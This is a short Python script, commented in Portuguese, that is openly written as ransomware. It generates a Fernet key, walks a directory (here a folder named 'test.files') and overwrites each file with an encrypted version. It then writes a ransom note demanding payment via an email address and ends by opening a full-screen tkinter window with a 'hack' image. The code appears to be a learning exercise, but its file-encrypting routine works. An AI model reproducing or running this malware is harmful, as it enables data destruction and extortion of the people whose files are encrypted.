from cryptography.fernet import Fernet
import os
import tkinter as tk

#1 gerar uma chave de criptografia

def geraChave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2 carregar a chave de criptografia

def carregaChave():
    return open("chave.key", "rb").read()

#3 criptografar os arquivos
def criptografaArquivos(arquivos, chave):
    f = Fernet(chave)
    with open(arquivos, "rb") as file:
        dados = file.read()
    dadosCriptografados = f.encrypt(dados)
    with open(arquivos, "wb") as file:
        file.write(dadosCriptografados)

#4 encontrar arquivos para criptografar
def encontraArquivos(diretorio):
    lista=[]
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

#5 mensagem de resgate
def mensagemResgate():
    with open("LEIAISSO.txt", "w") as file:
        file.write("Seus arquivos foram criptografados! Para descriptografá-los,\n você precisa pagar o resgate.\n Entre em contato com o e-mail: resgate@ransomware.com")

#6 executar o ransomware
def main():
    geraChave()
    chave = carregaChave()
    arquivos = encontraArquivos("test.files")
    for arquivo in arquivos:
        criptografaArquivos(arquivo, chave)
    mensagemResgate()
    print("Todos os arquivos foram criptografados com sucesso!")

if __name__ == "__main__":
    main()

def mostrarJanela():
    janela = tk.Tk()

    janela.title("teste")
    janela.geometry("1920x1080")
    janela.resizable(False, False)

    #fundo da janela
    janela.configure(bg="black")

    #carregar a imagem de fundo
    imagen = tk.PhotoImage(file="imagenHack.png")  
    #colocar a imagem de fundo na janela
    fundo = tk.Label(janela, image=imagen)
    fundo.place(x=0, y=0, relwidth=1, relheight=1)

    titulo = tk.Label(
        janela,
        text="Teste confiramdo",
        font=("Arial", 16, "bold")
    )
    titulo.pack(pady=30)

    mensagem = tk.Label(
        janela,
        text="Interface iniciada com sucesso!",
        font=("Arial", 11)
    )
    mensagem.pack(pady=10)

    janela.mainloop()

mostrarJanela()